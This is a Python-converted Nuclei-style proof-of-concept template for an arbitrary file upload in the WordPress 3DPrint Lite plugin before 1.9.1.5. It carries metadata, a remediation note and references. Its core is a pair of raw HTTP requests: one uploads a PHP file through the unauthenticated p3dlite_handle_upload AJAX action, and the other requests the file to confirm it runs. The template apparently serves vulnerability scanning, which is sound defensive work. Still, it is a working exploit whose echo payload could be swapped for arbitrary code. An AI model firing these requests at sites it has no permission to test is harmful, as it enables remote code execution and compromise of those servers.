# -*- coding: utf-8 -*-
# POC: WordPress 3DPrint Lite <1.9.1.5 - Arbitrary File Upload  [severity: high]
# 源文件: 3dprint-arbitrary-file-upload.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': '3dprint-arbitrary-file-upload',
 'info': {'name': 'WordPress 3DPrint Lite <1.9.1.5 - Arbitrary File Upload',
          'author': 'SecTheBit',
          'severity': 'high',
          'description': 'WordPress 3DPrint Lite plugin before 1.9.1.5 contains an arbitrary file '
                         'upload vulnerability. The p3dlite_handle_upload AJAX action of the '
                         'plugin does not have any authorization and does not check the uploaded '
                         'file. An attacker can upload arbitrary files to the server, which in '
                         'turn can be used to make the application execute file content as code, '
                         'As a result, an attacker can possibly obtain sensitive information, '
                         'modify data, and/or execute unauthorized operations.\n',
          'remediation': 'Upgrade to 1.9.1.5 or later.',
          'reference': ['https://wpscan.com/vulnerability/c46ecd0d-a132-4ad6-b936-8acde3a09282',
                        'https://www.exploit-db.com/exploits/50321'],
          'classification': {'cvss-metrics': 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H',
                             'cvss-score': 8.8,
                             'cwe-id': 'CWE-434'},
          'metadata': {'verified': True, 'max-request': 2},
          'tags': 'wpscan,edb,wordpress,wp,wp-plugin,fileupload,intrusive,3dprint'},
 'http': [{'raw': ['POST /wp-admin/admin-ajax.php HTTP/1.1\n'
                   'Host: {{Hostname}}\n'
                   'Accept-Encoding: gzip, deflate\n'
                   'Content-Type: multipart/form-data; '
                   'boundary=---------------------------54331109111293931601238262353\n'
                   '\n'
                   '-----------------------------54331109111293931601238262353\n'
                   'Content-Disposition: form-data; name="action"\n'
                   '\n'
                   'p3dlite_handle_upload\n'
                   '-----------------------------54331109111293931601238262353\n'
                   'Content-Disposition: form-data; name="file"; filename={{randstr}}.php\n'
                   'Content-Type: text/php\n'
                   '\n'
                   "<?php echo '3DPrint-arbitrary-file-upload'; ?>\n"
                   '-----------------------------54331109111293931601238262353--\n',
                   'GET /wp-content/uploads/p3d/{{randstr}}.php HTTP/1.1\nHost: {{Hostname}}\n'],
           'matchers': [{'type': 'dsl',
                         'dsl': ['contains(header_2, "text/html")',
                                 'status_code_2 == 200',
                                 "contains(body_2, '3DPrint-arbitrary-file-upload')"],
                         'condition': 'and'}]}]}
